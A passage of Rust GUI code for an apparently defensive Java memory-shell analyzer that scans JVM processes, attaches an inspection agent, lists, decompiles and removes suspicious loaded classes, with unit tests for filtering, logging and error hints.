                "尚未连接 agent".to_string(),
            ),
        };
        h_flex()
            .id("agent-status")
            .h(px(24.))
            .px_2()
            .items_center()
            .gap_2()
            .rounded_full()
            .border_1()
            .border_color(theme.border)
            .bg(theme.background)
            .child(div().size_2().flex_shrink_0().rounded_full().bg(dot))
            .child(
                div()
                    .max_w(px(150.))
                    .min_w_0()
                    .truncate()
                    .text_size(px(11.))
                    .text_color(color)
                    .child(text),
            )
            .tooltip(move |window, cx| Tooltip::new(full.clone()).build(window, cx))
            .into_any_element()
    }

    // ---------- 渲染：左侧连接面板 ----------

    fn render_sidebar(&self, cx: &mut Context<Self>) -> AnyElement {
        let theme = cx.theme().clone();
        let busy = self.busy.is_some();
        let has_process = self
            .selected_process
            .is_some_and(|ix| ix < self.processes.len());
        let connected = self.target.is_some();

        let scan = Button::new("scan")
            .small()
            .label("扫描")
            .loading(self.busy_with(Op::Scan))
            .disabled(busy)
            .tooltip("列出本机正在运行的 JVM 进程")
            .on_click(cx.listener(|this, _, _, cx| this.scan_processes(cx)));

        let inject_hint = if has_process {
            "向选中的进程注入 agent"
        } else {
            "先在进程列表里选择一个进程"
        };
        let inject = Button::new("inject")
            .primary()
            .label("注入选中进程")
            .loading(self.busy_with(Op::Inject))
            .disabled(busy || !has_process)
            .tooltip(inject_hint)
            .on_click(cx.listener(|this, _, _, cx| this.inject(cx)));

        let connect = Button::new("connect")
            .label("连接 agent")
            .loading(self.busy_with(Op::Connect))
            .disabled(busy)
            .tooltip("用上方主机、端口与密码连接已注入的 agent")
            .on_click(cx.listener(|this, _, window, cx| this.connect_remote(window, cx)));

        let shutdown = Button::new("shutdown")
            .danger()
            .outline()
            .label("关闭 agent")
            .loading(self.busy_with(Op::Shutdown))
            .disabled(busy || !connected)
            .tooltip("停止目标进程里的 agent 监听，可重新注入恢复")
            .on_click(cx.listener(|this, _, _, cx| this.shutdown_agent(cx)));

        v_flex()
            .id("sidebar")
            .size_full()
            .overflow_y_scroll()
            .p_3()
            .gap_2()
            .bg(theme.sidebar)
            .text_color(theme.sidebar_foreground)
            .child(section_header(
                "目标进程",
                Some(scan.into_any_element()),
                &theme,
            ))
            .child(form_row(
                "JDK 路径",
                metrics::LABEL_W,
                Input::new(&self.jdk_input),
                &theme,
            ))
            .child(self.render_proc_list(cx, &theme))
            .child(div().w_full().child(inject))
            .child(div().mt_2())
            .child(section_header(
                "agent 连接",
                Some(self.status_pill(&theme)),
                &theme,
            ))
            .child(
                h_flex()
                    .items_center()
                    .gap_2()
                    .child(
                        div()
                            .w(px(metrics::LABEL_W_SM))
                            .flex_shrink_0()
                            .text_size(px(12.))
                            .text_color(theme.muted_foreground)
                            .child("主机"),
                    )
                    .child(div().flex_1().min_w_0().child(Input::new(&self.host_input)))
                    .child(
                        div()
                            .w(px(metrics::LABEL_W_SM))
                            .flex_shrink_0()
                            .text_size(px(12.))
                            .text_color(theme.muted_foreground)
                            .child("端口"),
                    )
                    .child(
                        div()
                            .w(px(76.))
                            .flex_shrink_0()
                            .child(Input::new(&self.port_input)),
                    ),
            )
            .child(form_row(
                "密码",
                metrics::LABEL_W_SM,
                Input::new(&self.password_input).mask_toggle(),
                &theme,
            ))
            .child(div().w_full().child(connect))
            .child(div().flex_1())
            .child(div().h(px(1.)).flex_shrink_0().bg(theme.sidebar_border))
            .child(div().w_full().child(shutdown))
            .into_any_element()
    }

    fn render_proc_list(&self, cx: &Context<Self>, theme: &Theme) -> AnyElement {
        let view = cx.entity();
        let mut list = div()
            .id("proc-list")
            .flex_1()
            .min_h(px(metrics::PROC_LIST_MIN))
            .overflow_y_scroll()
            .border_1()
            .border_color(theme.border)
            .rounded_md()
            .bg(theme.background);

        if self.processes.is_empty() {
            list = list.child(
                v_flex()
                    .items_center()
                    .justify_center()
                    .gap_1()
                    .p_3()
                    .text_center()
                    .child(
                        Icon::new(IconName::Inbox)
                            .size_4()
                            .text_color(theme.muted_foreground),
                    )
                    .child(
                        div()
                            .text_size(px(12.))
                            .text_color(theme.muted_foreground)
                            .child("尚未扫描进程"),
                    )
                    .child(
                        div()
                            .text_size(px(12.))
                            .text_color(theme.muted_foreground)
                            .child("点击「扫描」列出本机 JVM"),
                    ),
            );
        } else {
            list = list.children(self.processes.iter().enumerate().map(|(ix, process)| {
                let selected = self.selected_process == Some(ix);
                let row_view = view.clone();
                let full = process.display.clone();
                div()
                    .id(ElementId::NamedInteger("proc".into(), ix as u64))
                    .h(px(metrics::ROW))
                    .w_full()
                    .flex_shrink_0()
                    .flex()
                    .items_center()
                    .text_size(px(12.))
                    .when(selected, |this| this.bg(theme.list_active))
                    .when(!selected, |this| {
                        this.hover(|style| style.bg(theme.list_hover))
                    })
                    .child(
                        div()
                            .w(px(metrics::ACCENT_BAR))
                            .h_full()
                            .flex_shrink_0()
                            .when(selected, |this| this.bg(theme.list_active_border)),
                    )
                    .child(
                        h_flex()
                            .w(px(64.))
                            .flex_shrink_0()
                            .justify_end()
                            .pl_2()
                            .font_family(theme.mono_font_family.clone())
                            .text_color(if selected {
                                theme.foreground
                            } else {
                                theme.muted_foreground
                            })
                            .child(process.pid.to_string()),
                    )
                    .child(
                        div()
                            .flex_1()
                            .min_w_0()
                            .pl_2()
                            .pr_2()
                            .truncate()
                            .child(process.display.clone()),
                    )
                    .tooltip(move |window, cx| Tooltip::new(full.clone()).build(window, cx))
                    .on_click(move |_, _, cx| {
                        row_view.update(cx, |this, cx| {
                            this.selected_process = Some(ix);
                            cx.notify();
                        })
                    })
            }));
        }

        list.into_any_element()
    }

    // ---------- 渲染：工具栏（页签 + 搜索） ----------

    fn render_toolbar(&self, cx: &mut Context<Self>) -> AnyElement {
        let theme = cx.theme().clone();
        let busy = self.busy.is_some();
        let view = cx.entity();
        let tabs = TabBar::new("kind-tabs")
            .segmented()
            .small()
            .selected_index(self.kind_tab.index())
            .on_click(move |ix, _window, cx| {
                let tab = KindTab::from_index(*ix);
                view.update(cx, |this, cx| this.set_tab(tab, cx));
            })
            .children(
                KindTab::TABS
                    .iter()
                    .map(|tab| Tab::new().label(tab.label()).disabled(busy)),
            );

        h_flex()
            .h(px(metrics::TOOLBAR))
            .flex_shrink_0()
            .items_center()
            .gap_3()
            .px_3()
            .border_b_1()
            .border_color(theme.border)
            .bg(theme.background)
            .child(tabs)
            .child(div().flex_1())
            .child(
                h_flex()
                    .flex_shrink_0()
                    .items_center()
                    .gap_2()
                    .child(self.render_filter_menu(cx))
                    .child(
                        div().w(px(240.)).flex_shrink_0().child(
                            Input::new(&self.search_input).cleanable(true).prefix(
                                Icon::new(IconName::Search)
                                    .size_4()
                                    .text_color(theme.muted_foreground),
                            ),
                        ),
                    )
                    .child(
                        Toggle::new("regex-mode")
                            .label("正则")
                            .checked(self.regex_mode)
                            .on_click({
                                let view = cx.entity().downgrade();
                                move |checked, _window, cx| {
                                    view.update(cx, |this, cx| this.set_regex_mode(*checked, cx))
                                        .ok();
                                }
                            }),
                    ),
            )
            .into_any_element()
    }

    /// 预设表达式菜单：应用 / 保存 / 删除
    fn render_filter_menu(&self, cx: &mut Context<Self>) -> impl IntoElement {
        let theme = cx.theme().clone();
        let presets = self.filter_presets.clone();
        let current = self.search_input.read(cx).value().trim().to_string();
        let regex_mode = self.regex_mode;
        let view = cx.entity().downgrade();

        Button::new("filter-presets")
            .xsmall()
            .ghost()
            .tooltip("预设筛选表达式")
            .icon(
                Icon::new(IconName::BookOpen)
                    .size_4()
                    .text_color(theme.muted_foreground),
            )
            .dropdown_menu(move |mut menu, _, _| {
                if presets.is_empty() {
                    menu = menu.item(PopupMenuItem::new("（暂无预设）").disabled(true));
                }
                for (ix, preset) in presets.iter().enumerate() {
                    let tag = if preset.regex { "[正则]" } else { "[包含]" };
                    let is_current = preset.pattern == current && preset.regex == regex_mode;
                    let view = view.clone();
                    menu = menu.item(
                        PopupMenuItem::new(format!("{tag} {}", preset.name))
                            .checked(is_current)
                            .on_click(move |_, window, cx| {
                                view.update(cx, |this, cx| this.apply_preset(ix, window, cx))
                                    .ok();
                            }),
                    );
                }
                menu = menu.separator();
                let view_save = view.clone();
                menu = menu.item(
                    PopupMenuItem::new("保存当前表达式为预设")
                        .disabled(current.is_empty())
                        .on_click(move |_, _, cx| {
                            view_save
                                .update(cx, |this, cx| this.save_current_preset(cx))
                                .ok();
                        }),
                );
                let has_current = presets.iter().any(|preset| preset.pattern == current);
                let view_delete = view.clone();
                menu = menu.item(
                    PopupMenuItem::new("删除与当前表达式相同的预设")
                        .disabled(!has_current)
                        .on_click(move |_, _, cx| {
                            view_delete
                                .update(cx, |this, cx| this.delete_current_preset(cx))
                                .ok();
                        }),
                );
                menu.scrollable(true).max_h(px(320.))
            })
            .anchor(gpui::Corner::TopRight)
    }

    // ---------- 渲染：类列表 ----------

    fn render_class_pane(&self, cx: &mut Context<Self>) -> AnyElement {
        let theme = cx.theme().clone();
        let total = self.classes.len();
        let shown = self.filtered.len();
        let count_text = if self.filter_error.is_some() {
            "表达式无效".to_string()
        } else if shown == total {
            format!("{total} 个")
        } else {
            format!("{shown} / {total} 个")
        };
        let busy = self.busy.is_some();
        let has_selection = self.selected_class.is_some();
        let kill_kind = self.kind_tab.kill_wire();

        let dump_disabled = busy || !has_selection;
        let dump_hint = if busy {
            "请等待当前操作完成"
        } else if has_selection {
            "导出字节码并反编译成 Java 源码"
        } else {
            "先在列表中选择一个类"
        };
        let kill_disabled = busy || !has_selection || kill_kind.is_none();
        let kill_hint = if busy {
            "请等待当前操作完成"
        } else if kill_kind.is_none() {
            "「全部」页签下不可查杀，请切换到具体类型页签"
        } else if has_selection {
            "清除该类的恶意方法体，需二次确认"
        } else {
            "先在列表中选择一个类"
        };

        let selected_line = match &self.selected_class {
            Some(class) => div()
                .flex_1()
                .min_w_0()
                .truncate()
                .font_family(theme.mono_font_family.clone())
                .text_color(theme.foreground)
                .child(class.clone()),
            None => div()
                .flex_1()
                .min_w_0()
                .text_color(theme.muted_foreground)
                .child("未选择类"),
        };

        v_flex()
            .size_full()
            .min_w_0()
            .bg(theme.background)
            .child(
                h_flex()
                    .h(px(metrics::PANE_HEADER))
                    .flex_shrink_0()
                    .items_center()
                    .gap_2()
                    .px_3()
                    .border_b_1()
                    .border_color(theme.border)
                    .child(
                        div()
                            .text_size(px(12.))
                            .font_weight(FontWeight::MEDIUM)
                            .child("类列表"),
                    )
                    .child(
                        div()
                            .text_size(px(12.))
                            .text_color(theme.muted_foreground)
                            .child(format!("{} · {count_text}", self.kind_tab.label())),
                    )
                    .child(div().flex_1())
                    .when_some(self.busy.as_ref(), |this, busy| {
                        this.child(
                            h_flex()
                                .items_center()
                                .gap_2()
                                .text_size(px(12.))
                                .text_color(theme.yellow_light)
                                .child(Spinner::new().xsmall())
                                .child(
                                    div()
                                        .max_w(px(220.))
                                        .truncate()
                                        .child(format!("执行中：{}", busy.what)),
                                ),
                        )
                    })
                    .when(self.busy.is_none() && shown > 0, |this| {
                        this.child(
                            div()
                                .max_w(px(160.))
                                .truncate()
                                .text_size(px(12.))
                                .text_color(theme.muted_foreground)
                                .child("双击查看源码"),
                        )
                    })
                    .child(
                        Button::new("refresh")
                            .xsmall()
                            .label("刷新")
                            .loading(self.busy_with(Op::List))
                            .disabled(self.busy.is_some() || self.target.is_none())
                            .tooltip("重新读取当前类型下的已加载类")
                            .on_click(cx.listener(|this, _, _, cx| this.refresh_classes(cx))),
                    ),
            )
            .child(self.render_class_list(cx, &theme))
            .child(
                v_flex()
                    .flex_shrink_0()
                    .p_3()
                    .gap_2()
                    .border_t_1()
                    .border_color(theme.border)
                    .bg(theme.secondary)
                    .child(
                        h_flex()
                            .items_center()
                            .gap_2()
                            .text_size(px(12.))
                            .child(
                                div()
                                    .flex_shrink_0()
                                    .text_color(theme.muted_foreground)
                                    .child("已选"),
                            )
                            .child(selected_line),
                    )
                    .child(
                        h_flex()
                            .gap_2()
                            .child(
                                div().flex_1().min_w_0().child(
                                    Button::new("dump")
                                        .primary()
                                        .label("dump + 反编译")
                                        .loading(self.busy_with(Op::Dump))
                                        .disabled(dump_disabled)
                                        .tooltip(dump_hint)
                                        .on_click(cx.listener(|this, _, _, cx| {
                                            this.dump_and_decompile(cx)
                                        })),
                                ),
                            )
                            .child(div().w(px(8.)))
                            .child(
                                div().flex_1().min_w_0().child(
                                    Button::new("kill")
                                        .danger()
                                        .outline()
                                        .label("查杀此类")
                                        .loading(self.busy_with(Op::Kill))
                                        .disabled(kill_disabled)
                                        .tooltip(kill_hint)
                                        .on_click(cx.listener(|this, _, window, cx| {
                                            this.kill_selected(window, cx)
                                        })),
                                ),
                            ),
                    ),
            )
            .into_any_element()
    }

    fn render_class_list(&self, cx: &Context<Self>, theme: &Theme) -> AnyElement {
        let view = cx.entity();
        let list_theme = theme.clone();

        if self.target.is_none() {
            return empty_state(
                IconName::Inbox,
                "尚未连接 agent",
                "在左侧扫描并注入进程，或填写地址后连接 agent",
                theme,
            );
        }
        if let Some(err) = &self.filter_error {
            return empty_state(IconName::TriangleAlert, "正则表达式无效", err, theme);
        }
        if self.classes.is_empty() {
            return empty_state(
                IconName::Inbox,
                "当前类型下没有类",
                "切换类型页签，或点击标题栏的「刷新」重新读取",
                theme,
            );
        }
        if self.filtered.is_empty() {
            return empty_state(
                IconName::Search,
                "没有匹配的类",
                "换一个筛选词，或切换到其他类型页签",
                theme,
            );
        }

        div()
            .relative()
            .flex_1()
            .min_h_0()
            .overflow_hidden()
            .child(
                // 行方向弹性容器：交叉轴拉伸给虚拟列表一个确定高度，
                // 否则列表在块级父容器里按内容测量，可能得到 0 高度而不渲染
                div()
                    .absolute()
                    .top_0()
                    .left_0()
                    .right_0()
                    .bottom_0()
                    .flex()
                    .flex_row()
                    .child(
                        gpui::uniform_list(
                            "class-list",
                            self.filtered.len(),
                            move |range, _window, cx| {
                                let app = view.read(cx);
                                let mut rows = Vec::with_capacity(range.len());
                                for ix in range {
                                    let Some(class_ix) = app.filtered.get(ix).copied() else {
                                        continue;
                                    };
                                    let Some(name) = app.classes.get(class_ix) else {
                                        continue;
                                    };
                                    let is_selected =
                                        app.selected_class.as_deref() == Some(name.as_str());
                                    let row_view = view.clone();
                                    let full = name.clone();
                                    let picked = name.clone();
                                    rows.push(
                                        div()
                                            .id(ElementId::NamedInteger("cls".into(), ix as u64))
                                            .h(px(metrics::ROW))
                                            .w_full()
                                            .flex_shrink_0()
                                            .flex()
                                            .items_center()
                                            .text_size(px(12.))
                                            .font_family(list_theme.mono_font_family.clone())
                                            .when(is_selected, |this| {
                                                this.bg(list_theme.list_active)
                                            })
                                            .when(!is_selected, |this| {
                                                this.hover(|style| style.bg(list_theme.list_hover))
                                            })
                                            .child(
                                                div()
                                                    .w(px(metrics::ACCENT_BAR))
                                                    .h_full()
                                                    .flex_shrink_0()
                                                    .when(is_selected, |this| {
                                                        this.bg(list_theme.list_active_border)
                                                    }),
                                            )
                                            .child(
                                                div()
                                                    .px_2()
                                                    .min_w_0()
                                                    .truncate()
                                                    .when(is_selected, |this| {
                                                        this.font_weight(FontWeight::MEDIUM)
                                                    })
                                                    .child(name.clone()),
                                            )
                                            .tooltip(move |window, cx| {
                                                Tooltip::new(full.clone()).build(window, cx)
                                            })
                                            .on_click(move |event, _window, cx| {
                                                row_view.update(cx, |this, cx| {
                                                    this.selected_class = Some(picked.clone());
                                                    if event.click_count() >= 2 {
                                                        this.dump_and_decompile(cx);
                                                    } else {
                                                        cx.notify();
                                                    }
                                                })
                                            }),
                                    );
                                }
                                rows
                            },
                        )
                        .flex_1()
                        .min_w_0(),
                    ),
            )
            .into_any_element()
    }

    // ---------- 渲染：反编译输出 ----------

    fn render_code_pane(&self, window: &mut Window, cx: &mut Context<Self>) -> AnyElement {
        let theme = cx.theme().clone();
        let title = match &self.code_class {
            Some(class) => {
                let path = self.code_path.clone();
                div()
                    .id("code-class")
                    .flex_1()
                    .min_w_0()
                    .truncate()
                    .font_family(theme.mono_font_family.clone())
                    .text_size(px(12.))
                    .text_color(theme.secondary_foreground)
                    .child(class.clone())
                    .tooltip(move |window, cx| Tooltip::new(path.clone()).build(window, cx))
                    .into_any_element()
            }
            None => div()
                .flex_1()
                .min_w_0()
                .text_size(px(12.))
                .text_color(theme.muted_foreground)
                .child("未选择类")
                .into_any_element(),
        };

        let body: AnyElement = if self.code_class.is_none() {
            empty_state(
                IconName::File,
                "尚未查看任何类",
                "在类列表中双击一个类，这里会显示反编译后的源码",
                &theme,
            )
        } else {
            // markdown 围栏代码块：内容按字面呈现（Java 源码不含 ```），并开启
            // TextView 的选中支持——鼠标拖选后 Ctrl+C 直接复制选中文本
            let markdown = format!("```java\n{}\n```", self.code_text);
            TextView::markdown("code-view-md", markdown, window, cx)
                .selectable(true)
                .into_any_element()
        };

        v_flex()
            .size_full()
            .min_w_0()
            .bg(theme.background)
            .child(
                h_flex()
                    .h(px(metrics::PANE_HEADER))
                    .flex_shrink_0()
                    .items_center()
                    .gap_2()
                    .px_3()
                    .border_b_1()
                    .border_color(theme.border)
                    .child(
                        div()
                            .text_size(px(12.))
                            .font_weight(FontWeight::MEDIUM)
                            .child("反编译输出"),
                    )
                    .child(title)
                    .when(self.code_lines > 0, |this| {
                        this.child(
                            div()
                                .text_size(px(12.))
                                .text_color(theme.muted_foreground)
                                .child(format!("{} 行", self.code_lines)),
                        )
                    })
                    .when(self.code_class.is_some(), |this| {
                        this.child(Clipboard::new("copy-code").value(self.code_text.clone()))
                    }),
            )
            .child(
                div()
                    .id("code-view")
                    .flex_1()
                    .min_h_0()
                    .overflow_y_scroll()
                    .track_scroll(&self.code_scroll)
                    .vertical_scrollbar(&self.code_scroll)
                    .p_3()
                    .font_family(theme.mono_font_family.clone())
                    .text_size(px(12.))
                    .line_height(relative(1.5))
                    .child(body),
            )
            .into_any_element()
    }

    // ---------- 渲染：日志 ----------

    fn render_log_pane(&self, cx: &mut Context<Self>) -> AnyElement {
        let theme = cx.theme().clone();
        let count = self.logs.len();

        v_flex()
            .size_full()
            .bg(theme.background)
            .child(
                h_flex()
                    .h(px(metrics::LOG_HEADER))
                    .flex_shrink_0()
                    .items_center()
                    .gap_2()
                    .px_3()
                    .bg(theme.secondary)
                    .border_t_1()
                    .border_color(theme.border)
                    .child(
                        div()
                            .text_size(px(12.))
                            .font_weight(FontWeight::MEDIUM)
                            .child("日志"),
                    )
                    .child(
                        div()
                            .text_size(px(12.))
                            .text_color(theme.muted_foreground)
                            .child(format!("{count} 条")),
                    )
                    .child(div().flex_1())
                    .child(
                        Button::new("clear-log")
                            .ghost()
                            .xsmall()
                            .label("清空")
                            .disabled(count == 0)
                            .on_click(cx.listener(|this, _, _, cx| this.clear_logs(cx))),
                    ),
            )
            .child(
                div()
                    .id("log-scroll")
                    .flex_1()
                    .min_h_0()
                    .overflow_y_scroll()
                    .track_scroll(&self.log_scroll)
                    .vertical_scrollbar(&self.log_scroll)
                    .py_1()
                    .font_family(theme.mono_font_family.clone())
                    .text_size(px(12.))
                    .line_height(relative(1.5))
                    .children(self.logs.iter().map(|entry| {
                        h_flex()
                            .items_start()
                            .gap_2()
                            .px_3()
                            .py_0p5()
                            .child(
                                div()
                                    .flex_shrink_0()
                                    .text_color(theme.muted_foreground)
                                    .child(entry.time.clone()),
                            )
                            .child(
                                div()
                                    .w(px(32.))
                                    .flex_shrink_0()
                                    .text_color(log_color(entry.level, &theme))
                                    .child(entry.level.tag()),
                            )
                            .child(
                                div()
                                    .flex_1()
                                    .min_w_0()
                                    .text_color(log_color(entry.level, &theme))
                                    .child(entry.msg.clone()),
                            )
                    })),
            )
            .into_any_element()
    }

    // ---------- 渲染：工作区 ----------

    fn render_workspace(&self, window: &mut Window, cx: &mut Context<Self>) -> AnyElement {
        h_resizable("main-split")
            .child(
                resizable_panel()
                    .size(px(metrics::SIDEBAR))
                    .size_range(px(metrics::SIDEBAR_RANGE.0)..px(metrics::SIDEBAR_RANGE.1))
                    .child(self.render_sidebar(cx)),
            )
            .child(
                resizable_panel().child(
                    v_flex()
                        .size_full()
                        .min_w_0()
                        .min_h_0()
                        .child(self.render_toolbar(cx))
                        .child(
                            div().flex_1().min_h_0().child(
                                h_resizable("detail-split")
                                    .child(
                                        resizable_panel()
                                            .size(px(metrics::CLASS_PANE))
                                            .size_range(
                                                px(metrics::CLASS_PANE_RANGE.0)
                                                    ..px(metrics::CLASS_PANE_RANGE.1),
                                            )
                                            .child(self.render_class_pane(cx)),
                                    )
                                    .child(
                                        resizable_panel()
                                            .size_range(px(metrics::CODE_PANE_MIN)..Pixels::MAX)
                                            .child(self.render_code_pane(window, cx)),
                                    ),
                            ),
                        ),
                ),
            )
            .into_any_element()
    }
}

impl Render for AnalyzerApp {
    fn render(&mut self, window: &mut Window, cx: &mut Context<Self>) -> impl gpui::IntoElement {
        let theme = cx.theme().clone();
        v_flex()
            .relative()
            .size_full()
            .bg(theme.background)
            .text_color(theme.foreground)
            .text_size(px(13.))
            .child(
                v_resizable("vertical-split")
                    .child(resizable_panel().child(self.render_workspace(window, cx)))
                    .child(
                        resizable_panel()
                            .size(px(metrics::LOG_PANE))
                            .size_range(
                                px(metrics::LOG_PANE_RANGE.0)..px(metrics::LOG_PANE_RANGE.1),
                            )
                            .child(self.render_log_pane(cx)),
                    ),
            )
            // gpui-component 0.5 的对话框 / 通知 / 侧栏是浮层方法，需要应用渲染时自行挂载；
            // 缺了它们，确认框和错误/成功 toast 都不会显示
            .children(Root::render_sheet_layer(window, cx))
            .children(Root::render_dialog_layer(window, cx))
            .children(Root::render_notification_layer(window, cx))
    }
}

/// 轻量时间戳（HH:MM:SS，按本机时区）；取不到本地偏移时回退 UTC
fn now_hms() -> String {
    use std::sync::OnceLock;
    use std::time::{SystemTime, UNIX_EPOCH};

    static OFFSET: OnceLock<i64> = OnceLock::new();
    let offset = *OFFSET.get_or_init(local_utc_offset_secs);
    let secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs() as i64
        + offset;
    let secs = secs.rem_euclid(86_400);
    format!(
        "{:02}:{:02}:{:02}",
        secs / 3600,
        (secs / 60) % 60,
        secs % 60
    )
}

/// 本机相对 UTC 的偏移（秒）。Windows 下读系统时区；其它平台回退 UTC。
#[cfg(windows)]
fn local_utc_offset_secs() -> i64 {
    use std::mem::MaybeUninit;
    use windows_sys::Win32::System::Time::{
        GetTimeZoneInformation, TIME_ZONE_ID_INVALID, TIME_ZONE_INFORMATION,
    };

    // Win32 文档定义：TIME_ZONE_ID_DAYLIGHT = 2
    const TIME_ZONE_ID_DAYLIGHT: u32 = 2;

    let mut info = MaybeUninit::<TIME_ZONE_INFORMATION>::zeroed();
    // SAFETY: 传入指向已分配结构的可写指针；返回非 INVALID 时结构体已被系统填充。
    let state = unsafe { GetTimeZoneInformation(info.as_mut_ptr()) };
    if state == TIME_ZONE_ID_INVALID {
        return 0;
    }
    let info = unsafe { info.assume_init() };
    let minutes = info.Bias
        + if state == TIME_ZONE_ID_DAYLIGHT {
            info.DaylightBias
        } else {
            info.StandardBias
        };
    // Windows 的 Bias 是「本地时间 + Bias = UTC」，取反得到加在 UTC 上的偏移
    -(minutes as i64) * 60
}

#[cfg(not(windows))]
fn local_utc_offset_secs() -> i64 {
    0
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn kind_tab_index_roundtrip() {
        for (ix, tab) in KindTab::TABS.iter().enumerate() {
            assert_eq!(tab.index(), ix);
            assert_eq!(KindTab::from_index(ix), *tab);
        }
        assert_eq!(KindTab::from_index(KindTab::TABS.len()), KindTab::All);
    }

    #[test]
    fn kill_kind_matches_list_kind() {
        assert_eq!(KindTab::All.kill_wire(), None);
        for tab in &KindTab::TABS[1..] {
            let kill = tab.kill_wire().expect("typed tab has kill kind");
            assert_eq!(kill, tab.wire().trim_end_matches('s'));
        }
    }

    #[test]
    fn log_is_trimmed_after_cap() {
        let mut logs = Vec::new();
        for ix in 0..(LOG_CAP + 5) {
            push_log(
                &mut logs,
                LogEntry {
                    time: "00:00:00".to_string(),
                    level: LogLevel::Info,
                    msg: ix.to_string(),
                },
            );
        }
        // 超出上限时一次性裁到 LOG_TRIM_TO 条，随后继续增长但不再超过上限
        assert_eq!(logs.len(), LOG_CAP + 5 - 101);
        assert_eq!(logs.first().unwrap().msg, "101");
        assert_eq!(logs.last().unwrap().msg, "404");
    }

    #[test]
    fn filter_substring_matches_case_insensitive() {
        let classes: Vec<String> = ["com.example.foo", "org.apache.jsp.Mem", "com.example.baz"]
            .iter()
            .map(|name| name.to_string())
            .collect();
        let lower: Vec<String> = classes.iter().map(|name| name.to_lowercase()).collect();
        let (out, err) = compute_filter(&classes, &lower, "JSP", false);
        assert_eq!(out, vec![1]);
        assert!(err.is_none());
        let (out, _) = compute_filter(&classes, &lower, "", false);
        assert_eq!(out, vec![0, 1, 2]);
        let (out, _) = compute_filter(&classes, &lower, "missing", false);
        assert!(out.is_empty());
    }

    #[test]
    fn filter_regex_is_case_insensitive_and_reports_errors() {
        let classes: Vec<String> = ["org.apache.jsp.Mem", "com.example.FooFilter"]
            .iter()
            .map(|name| name.to_string())
            .collect();
        let lower: Vec<String> = classes.iter().map(|name| name.to_lowercase()).collect();
        let (out, err) = compute_filter(&classes, &lower, "jsp", true);
        assert_eq!(out, vec![0]);
        assert!(err.is_none());
        let (out, _) = compute_filter(&classes, &lower, "(mem|filter)$", true);
        assert_eq!(out, vec![0, 1]);
        let (out, err) = compute_filter(&classes, &lower, "([unclosed", true);
        assert!(out.is_empty());
        assert!(err.is_some());
    }

    #[test]
    fn failure_hint_is_appended_to_message() {
        let text = with_hint("agent error: bad password".to_string());
        assert!(text.starts_with("agent error: bad password"));
        assert!(text.contains("密码"));
        assert!(text.ends_with('）'));
    }

    #[test]
    fn recovery_hint_covers_common_failures() {
        assert!(recovery_hint("agent error: bad password")
            .unwrap()
            .contains("密码"));
        assert!(
            recovery_hint("连接失败: 由于目标计算机积极拒绝，无法连接。(os error 10061)")
                .unwrap()
                .contains("注入")
        );
        assert!(
            recovery_hint("inject pid 1: Non-numeric value found - int expected")
                .unwrap()
                .contains("JDK")
        );
        assert!(recovery_hint("something unexpected").is_none());
    }
}
